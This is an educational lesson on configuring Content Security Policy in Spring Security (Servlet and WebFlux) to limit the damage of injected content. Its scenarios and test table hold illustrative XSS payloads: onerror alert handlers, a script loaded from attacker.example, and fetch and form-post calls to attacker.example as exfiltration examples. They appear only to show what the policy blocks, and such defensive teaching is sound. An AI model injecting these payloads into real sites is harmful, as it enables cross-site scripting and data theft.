# CSP and Its Role in Reducing the Impact of Injected Content

> **Chapter:** Content Security Policy (CSP)  
> **Scope:** Protecting web applications with Spring Security in both Servlet and Reactive stacks.

## 1. Why Does an Application Need CSP?

This lesson belongs to the `SPRING_SECURITY_HTTP_PROTECTION` module: applying HTTP and browser defense layers in Spring Security, from CSRF, CORS, security headers, CSP, and HSTS to HTTP firewall and session protection. Here, the focus is **Content Security Policy (CSP)**: how to reduce the executability and limit the harm of untrusted content injected into a page. Learners will connect this mechanism to configurations for Servlet and Reactive, test web attack scenarios, and analyze conflicts during deployment.

Imagine a news page displaying comments. A developer accidentally inserts a comment string into HTML without escaping special characters:

~~~html
<!-- Illustrating a bug: comment data is injected as HTML -->
<div class="comment">
  <img src="non-existent" onerror="alert('XSS')">
</div>
~~~

If the browser treats this content as markup and allows the `onerror` event handler to execute, JavaScript code chosen by the commenter can run in the website's context. This is a form of **cross-site scripting (XSS)**. A real payload could manipulate the UI, send requests under the logged-in session's identity, read data accessible to JavaScript, or deceive users.

The first line of defense remains context-aware data handling: HTML-encoding when outputting text, avoiding unsafe DOM APIs, and sanitizing HTML if the application genuinely allows users to input HTML. However, a bug can slip through or originate in a UI library. **CSP is a supplementary defense layer enforced by the browser**, designed to reduce the chance of turning a content injection bug into arbitrary script execution and to restrict certain resource loading paths, network connections, or form submissions.

After this lesson, you should be able to explain:

1. Where CSP is sent from and how the browser decides to block an action.
2. Why CSP can reduce the impact of XSS but does not fix the underlying data injection bug.
3. How to configure a basic policy with Spring Security Servlet and WebFlux.
4. How to observe violations, verify policies, and recognize overly broad configurations.

## 2. Mechanism: Server Announces the Policy, Browser Enforces It

The server can return the `Content-Security-Policy` HTTP header alongside an HTML document:

~~~http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'
~~~

*Directives* are individual rules for each type of behavior. In the example:

- `default-src 'self'` sets the fallback source to the same origin for resource types that support fallback.
- `script-src 'self'` only allows loading scripts from the same origin; it does **not** automatically allow inline scripts, event handler attributes like `onclick`/`onerror`, or `javascript:` URLs.
- `object-src 'none'` forbids embedded plugin content via `object`/`embed`.
- `base-uri 'self'` restricts the `<base>` tag's URL to avoid altering how relative links are resolved.
- `form-action 'self'` restricts form submission targets to the same origin.

`'self'` means **same origin** (scheme, host, and port), not all subdomains. `'none'` means no sources are allowed. CSP keywords such as `'self'`, `'none'`, and `'unsafe-inline'` must be enclosed in single quotes inside the header value.

The processing flow can be visualized as follows:

~~~mermaid
flowchart TD
    A[Browser receives HTML page and CSP header] --> B[Parse directives]
    B --> C[Page requests to run script or load resource]
    C --> D{Does behavior comply with CSP?}
    D -- Yes --> E[Browser allows it subject to standard checks]
    D -- No --> F[Browser blocks behavior]
    F --> G[Report violation in DevTools; send report if configured]
~~~

**Important boundary:** CSP does not inspect whether input data is "malicious" and does not remove injected HTML. CSP decides whether page behaviors conform to the policy. Injected HTML faking a login button can still appear, even when inline scripts are blocked.

### Directives Commonly Related to Injected Content

| Directive | Controls | Defensive Role |
|---|---|---|
| `script-src` | Sources and execution methods for JavaScript | Reduces the chance of executing attacker-injected scripts or handlers |
| `script-src-attr` | JavaScript in event handler attributes | Fine-tunes rules for `onclick`, `onerror`; when omitted, the browser uses the appropriate fallback rule |
| `object-src` | `object`, `embed`, and plugin content | Narrows legacy active content surfaces |
| `base-uri` | `<base href="...">` value | Reduces the risk of hijacking relative URLs in the document |
| `connect-src` | Script-initiated connections such as `fetch`, XHR, WebSocket | Limits destinations for sending/receiving data via script APIs |
| `img-src` | Image sources | Restricts one outbound resource-loading path, including injected images |
| `form-action` | Form submission targets | Reduces the ability to submit forms to unintended domains |
| `frame-ancestors` | Sources allowed to embed **the current page** in a frame | Restricts unauthorized framing of the page; helps prevent clickjacking |
| `style-src` | CSS sources and inline styles via fallback | Limits stylesheets; may affect UI libraries using inline styles |
| `default-src` | Fallback value for many fetch directives | Provides a more closed default when a specific resource type is omitted |

Not every directive inherits `default-src`: notably, **`form-action`, `frame-ancestors`, and `base-uri` must be configured explicitly**. In addition, `frame-ancestors` controls who embeds your page, whereas `frame-src` controls the frames that *your page* is allowed to load.

## 3. How Does CSP Reduce the Impact of Injected Content?

Consider the policy:

~~~http
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; connect-src 'self'; img-src 'self'
~~~

**Scenario A — injecting inline executable code.** A comment contains `<script>alert('XSS')</script>` or an image tag with `onerror="alert('XSS')"`. If the injected content is parsed by the browser as potentially executable HTML, `script-src 'self'` does not grant permission for inline JavaScript. The browser blocks execution and logs a CSP violation. Whether a script can run at a given injection point also depends on how the application constructs the DOM; CSP is an additional blocking condition.

**Scenario B — injecting a script loaded from an external domain.** A payload attempts to add `<script src="https://attacker.example/payload.js"></script>`. This script source is not on the same origin as the application, so it violates `script-src 'self'`. However, a script hosted on **the allowed origin itself** can still be loaded. Therefore, a policy based solely on a host allowlist does not provide absolute protection against XSS if the origin itself hosts untrusted script paths.

**Scenario C — exfiltrating data.** If a malicious script manages to run, `connect-src 'self'` can block `fetch`/XHR to external servers; `form-action 'self'` and `img-src 'self'` further reduce exfiltration paths via forms and image loads. These are **per-mechanism** restrictions: they are not a guarantee that every exfiltration or redirection method is prevented.

**Scenario D — injecting a spoofed UI.** An attacker injects a form that looks like a login form. CSP does not automatically remove that form. `form-action 'self'` can block direct submissions to an external domain, but cannot guarantee that the displayed content is accurate or non-phishing. The application still must handle untrusted HTML sources properly.

Summary under a defense-in-depth model:

| Defense Layer | What It Solves | What It Does Not Solve |
|---|---|---|
| Context-aware escaping, auto-escaping templates | Prevents data strings from being interpreted as HTML/JS code | Does not automatically protect every other injection path or buggy plugin |
| Trusted HTML sanitizer | Restricts markup when the product allows HTML input | Does not guarantee absolute safety against all config or browser bugs |
| CSP with strict `script-src` | Reduces the ability to run unauthorized JavaScript | Does not fix an already injected DOM; does not replace source-level XSS prevention |
| `connect-src`, `form-action`, `img-src` | Narrows certain communication paths to external sources | Does not block all navigation, leakage, or same-origin script behaviors |
| `HttpOnly`/`Secure`/`SameSite` cookies, CSRF protection | Reduces the impact of other attack classes on sessions and HTTP requests | Does not replace CSP or XSS remediation |

For example, with Thymeleaf, when rendering plain-text comments, prefer:

~~~html
<p th:text="${comment}"></p>
~~~

Thymeleaf escapes the content in `th:text` for the HTML context. If changed to `th:utext` to insert untrusted HTML into the DOM, the application creates an additional content injection surface; having CSP enabled does not make this choice safe.

## 4. Designing a Sensible Starting Policy

For a demo application serving all JavaScript, CSS, and images from the same origin, you can start with:

~~~http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self'; font-src 'self'; connect-src 'self'; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'
~~~

This is an **illustrative policy** that must be adjusted to actual resources. It disallows inline JavaScript and inline CSS, blocks scripts and stylesheets from external CDNs, and prevents other pages from embedding the application in a frame. If the frontend uses CDNs, WebSockets, OAuth redirects, external fonts, widgets, or analytics tools, each requirement must be analyzed to open only the corresponding directive. For instance, WebSockets may require adding a `wss://...` endpoint to `connect-src`.

A few principles when expanding:

1. Start with only the sources actually used; specify exact origins and resource types rather than adding overly broad `*` or `https:`.
2. Avoid `'unsafe-inline'` in `script-src`: it allows regular inline scripts and forfeits much of the anti-XSS value. Avoid `'unsafe-eval'` unless you fully understand its impact.
3. Avoid automatically allowing `data:`/`blob:` in `script-src`. For `img-src`, `data:` is sometimes a legitimate need, though it should still be an intentional decision.
4. Set `object-src 'none'` and an appropriate `base-uri`; do not rely on `default-src` to protect them.
5. Verify the policy on **actual HTML responses**, including error pages and login pages served by the system; CSP only applies when the browser receives the appropriate policy for that document.

If the application still needs legitimate inline scripts, prefer moving them to static script files or using controlled **nonces/hashes** rather than enabling `'unsafe-inline'`:

- **Nonce:** the server generates a new unpredictable value for **each HTTP response**, placing the same value in `script-src 'nonce-...'` and the `nonce` attribute of trusted `script` tags. Nonces must never be hard-coded or statically reused. For cached HTML, ensure the header and the page content containing the nonce match within the same response.
- **Hash:** declare `'sha256-...'` for the exact content of a stable inline script. Even a minor change in the script requires recomputing the hash.
- **`'strict-dynamic'`:** combined with a nonce or hash so that already-trusted scripts can load further scripts in supporting browsers. This feature changes how host allowlists apply; carefully review the script loading chain and test on target browsers.

An example **only illustrating the relationship**—do not use the nonce in the example as a fixed value in production:

~~~http
Content-Security-Policy: script-src 'nonce-r4nD0mV4luE6Cw9'; object-src 'none'; base-uri 'none'
~~~

~~~html
<script nonce="r4nD0mV4luE6Cw9">
  initializeApp();
</script>
~~~

Configuring `policyDirectives(...)` in Spring Security **does not automatically generate or attach a nonce** to HTML. To use nonces, you must design a flow that generates a value per response, passes it to the template renderer, and sets the header consistently. Avoid configuring two overlapping CSP values without understanding that the browser enforces every policy it receives.

## 5. Spring Security Configuration for Servlet

In a Spring MVC application running on the Servlet stack, declare the policy via `SecurityFilterChain`. The example below follows the lambda DSL style of modern Spring Security versions:

~~~java
import org.springframework.context.annotation.Bean;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.web.SecurityFilterChain;

// Place inside the application's appropriate @Configuration class.
@Bean
SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
    http.headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives(
                "default-src 'self'; " +
                "script-src 'self'; " +
                "style-src 'self'; " +
                "img-src 'self'; " +
                "connect-src 'self'; " +
                "object-src 'none'; " +
                "base-uri 'self'; " +
                "form-action 'self'; " +
                "frame-ancestors 'none'"
            )
        )
    );

    return http.build();
}
~~~

Spring Security can set several default security headers, but it **does not choose a CSP on behalf of the application**, because the list of valid sources depends on the UI and active integrations. After adding the configuration, use the browser's Network tool or `curl` to confirm that the HTML document response includes the header:

~~~bash
curl -I http://localhost:8080/
~~~

If `/` redirects, returns an error, or sits behind a proxy/CDN, check the response of the final HTML page that the browser actually renders as well. A header present only on a JSON API response will not set a policy for an HTML page served from a different origin.

## 6. Spring Security Configuration for Reactive (WebFlux)

With WebFlux, apply the same idea via `SecurityWebFilterChain` and `ServerHttpSecurity`:

~~~java
import org.springframework.context.annotation.Bean;
import org.springframework.security.config.web.server.ServerHttpSecurity;
import org.springframework.security.web.server.SecurityWebFilterChain;

// Place inside the WebFlux application's appropriate @Configuration class.
@Bean
SecurityWebFilterChain springSecurityFilterChain(ServerHttpSecurity http) {
    http.headers(headers -> headers
        .contentSecurityPolicy(csp -> csp
            .policyDirectives(
                "default-src 'self'; " +
                "script-src 'self'; " +
                "style-src 'self'; " +
                "img-src 'self'; " +
                "connect-src 'self'; " +
                "object-src 'none'; " +
                "base-uri 'self'; " +
                "form-action 'self'; " +
                "frame-ancestors 'none'"
            )
        )
    );

    return http.build();
}
~~~

The main difference lies in the security configuration API between Servlet and Reactive; **the party enforcing CSP is still the browser**. When the frontend runs on a separate domain and only calls the WebFlux backend via APIs, the frontend document's CSP must be configured where the HTML page is served (frontend server, reverse proxy, or CDN). CSP is not the mechanism that decides whether a cross-origin request is accepted by the backend; that responsibility belongs to the CORS policy.

## 7. Verification with Attack Scenarios and Browser Tools

To evaluate properly, distinguish between **the header being returned** and **the blocking mechanism actually working**. A repeatable workflow:

1. Open an HTML page served from the configured application. In Network, select the document request and confirm `Content-Security-Policy` appears in the response headers.
2. In a practice environment, intentionally create an untrusted HTML rendering point. Try injecting `<img src="x" onerror="alert('xss')">`. With `script-src 'self'` and no matching inline permission, this handler must be blocked.
3. Inspect DevTools Console or the Issues tab: the browser typically reports that the inline script was refused under the `script-src` directive.
4. Try loading a script from an external origin and inspect the request or violation message; then try loading a static script from the same origin to see the limits of a host-based policy.
5. Try loading a stylesheet, font, or image that the application genuinely needs. If blocked, identify which directive caused the failure and open only the required source.
6. Switch to a reporting policy before broad enforcement in a live system, monitor legitimate violations, and roll out the blocking policy gradually.

An expected-results table when using the policy from Section 4:

| Test Behavior in Page | Expected Result | Reason |
|---|---|---|
| Executing `onerror="alert(1)"` from injected content | Blocked | Inline handlers/scripts are disallowed |
| Loading `https://attacker.example/x.js` | Blocked | Not covered by `script-src 'self'` |
| Loading legitimate `/js/app.js` from the same origin | Can be allowed | Matches `'self'` source, provided no other policy restricts it |
| `fetch("https://attacker.example/collect")` from an already-running script | Blocked by CSP | `connect-src 'self'` |
| Submitting a form to `https://attacker.example/login` | Blocked by CSP | `form-action 'self'` |
| Injecting spoofed HTML without running JS | May still render | CSP does not sanitize the DOM |
| External page embedding the current page in an `iframe` | Blocked | `frame-ancestors 'none'` |

**Note on testing methodology:** payload examples are strictly for controlled learning environments. A script you type directly in the DevTools Console may be subject to different conditions than a script injected into HTML, so clearly identify the injection point and execution path before concluding that CSP blocked a vulnerability.

### Automated Header Verification with Servlet

When the application has a `/` route for testing, MockMvc can confirm the policy is present:

~~~java
import static org.hamcrest.Matchers.containsString;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.header;

// Inside a test class configured with MockMvc and Spring Security filters.
mockMvc.perform(get("/"))
    .andExpect(header().string(
        "Content-Security-Policy",
        containsString("script-src 'self'")
    ));
~~~

### Automated Header Verification with Reactive

~~~java
// Inside a WebTestClient test class pointing to an actual HTML route.
webTestClient.get()
    .uri("/")
    .exchange()
    .expectHeader()
    .valueMatches(
        "Content-Security-Policy",
        ".*script-src 'self'.*"
    );
~~~

These tests verify **that the server layer returns the header**; they do not replace browser testing for inline scripts, DOM XSS, or application compatibility.

## 8. Report-Only: Observing Violations Before Blocking

For a live website, turning on a strict CSP immediately can break the frontend because libraries use inline scripts, inline styles, external fonts, or unlisted connection endpoints. Browsers support a separate header:

~~~http
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'
~~~

In **Report-Only** mode, the browser evaluates the policy and logs violations, but **does not block behavior solely due to this reporting policy**. This is the probing step before moving the policy into the enforcing `Content-Security-Policy` header. If the response simultaneously contains another enforcing CSP, that CSP can still block actions.

Violation reports can be collected via the Reporting API (e.g., `Reporting-Endpoints`/`report-to` in supporting environments) or `report-uri` for compatibility with some older browsers; verify browser support and configure an actual collection endpoint. **Setting only the Report-Only header does not mean reports will automatically be sent to the server.** Violations can also be observed in DevTools.

When analyzing reports, watch out for these issues:

- **Legitimate violations:** application-generated inline scripts, third-party scripts, dynamic stylesheets, actually used CDNs. Consider moving scripts to files, using nonces/hashes, or explicitly allowing the needed sources.
- **Noise:** browser extensions, developer tools, and third-party modifications can generate reports not representative of typical users.
- **Data and system load:** reports may contain URLs or page details; minimize sensitive data in logs, control access to the endpoint, and rate-limit traffic.
- **Compatibility:** not every directive and reporting mechanism is supported uniformly; test across target browsers.

Practical rollout path: (1) inventory resource sources, (2) test Report-Only and analyze, (3) remove unnecessary inline scripts/styles, (4) enforce the policy on a controlled scope, (5) monitor errors and adjust intentionally.

## 9. Diagnosing Common CSP Errors

| Symptom | Common Cause | Resolution |
|---|---|---|
| Page loads, but buttons or menus do not work | Inline scripts or `onclick` handlers are blocked | Move logic to a valid JS file or use a nonce/hash |
| CSS fails to apply, broken layout | `style-src` disallows the stylesheet or inline styles | Check actual CSS sources; adjust the directive within proper scope |
| Frontend cannot call API even though backend is running | `connect-src` does not allow the API origin | Add the exact API origin to `connect-src`; check CORS separately |
| Cannot connect to WebSocket | `connect-src` does not allow `wss://...` | Declare the exact WebSocket endpoint |
| Error occurs only behind a CDN/reverse proxy | Header missing, altered, or multiple CSPs applied together | Compare the actual browser response with responses from the app and proxy |
| CSP is on API responses, yet the page still executes injected scripts | HTML is served by another service/origin or CSP is too broad | Inspect the HTML document's response; review `script-src` |
| Reports are generated, yet scripts still run | Using `Content-Security-Policy-Report-Only` | Move the validated policy to the enforcing header after testing |
| `default-src 'none'` is set, yet forms still submit externally | Missing `form-action` | Configure `form-action` directly |

Configuration pitfalls to recognize:

- **Adding `'unsafe-inline'` as a "quick fix" for the UI:** removes the most important block against many XSS payloads.
- **Allowing all CDNs or wildcards:** a trusted yet compromised source can serve malicious scripts; broad host allowlists weaken CSP.
- **Using a static nonce:** an attacker can learn and attach that value to injected scripts; a nonce must be unpredictable and vary per response.
- **Setting CSP only via `<meta http-equiv="Content-Security-Policy">`:** meta tags have limitations, such as not supporting `frame-ancestors` or Report-Only; an HTTP header is preferred.
- **Confusing CSP with CORS or CSRF:** CSP guides browser loading/execution behavior on a document, CORS governs whether a frontend can read cross-origin responses, and CSRF protection mitigates forged requests; each layer has its own role.
- **Assuming CSP provides absolute protection:** DOM XSS, HTML injection, scripts from allowed origins, user-initiated actions, and channels outside directive scope still require other defenses.

## 10. Hands-On Exercise and Self-Assessment Questions

**Hands-on exercise:** Create a demo page with a `/js/app.js` file, a `/css/app.css` file, and a properly escaped comment display area. Configure CSP per Section 4 for Servlet or WebFlux, then:

1. Confirm same-origin static files still load and the CSP header is present on the HTML page.
2. In an isolated test environment, intentionally create an HTML injection point to verify that an `onerror` handler is blocked; record the DevTools message.
3. Test a script from an external origin, an external stylesheet, and a `fetch` request to an external origin. Note which directive triggers a violation for each action.
4. Switch to Report-Only and observe the difference between "a violation occurred" and "was blocked."
5. Fix violations from legitimate frontend code through code changes or minimal source allowlisting; do not add `'unsafe-inline'` just to silence errors.

**Self-check:**

- Why can `script-src 'self'` block `onerror`, yet still not guarantee that every XSS attempt fails?
- When is `connect-src` needed versus CORS, and why can the two mechanisms not replace each other?
- Why is `default-src` not enough to restrict form submission targets or which pages may embed the current page?
- Does a CSP header on a backend API protect an HTML page served from a different-origin frontend CDN?
- What must stay synchronized between the nonce in the CSP header and the nonce in `script` tags of each response?

## 11. Key Takeaways

CSP is a **supplementary browser defense layer** that helps restrict which scripts and resources can execute or load when an application has a content injection bug. It can reduce the impact of many XSS scenarios and limit certain communication channels, but it does not remove malicious HTML from the DOM, does not replace context-aware escaping/sanitization, and does not provide absolute protection against scripts from already-trusted sources.

When applying it with Spring Security, configure the policy on the **actual HTML page** responses, test in Servlet or WebFlux according to your deployment architecture, start with minimal sources, handle inline scripts through proper code design/nonces/hashes, test with Report-Only, and verify behavior in the browser before broad enforcement.
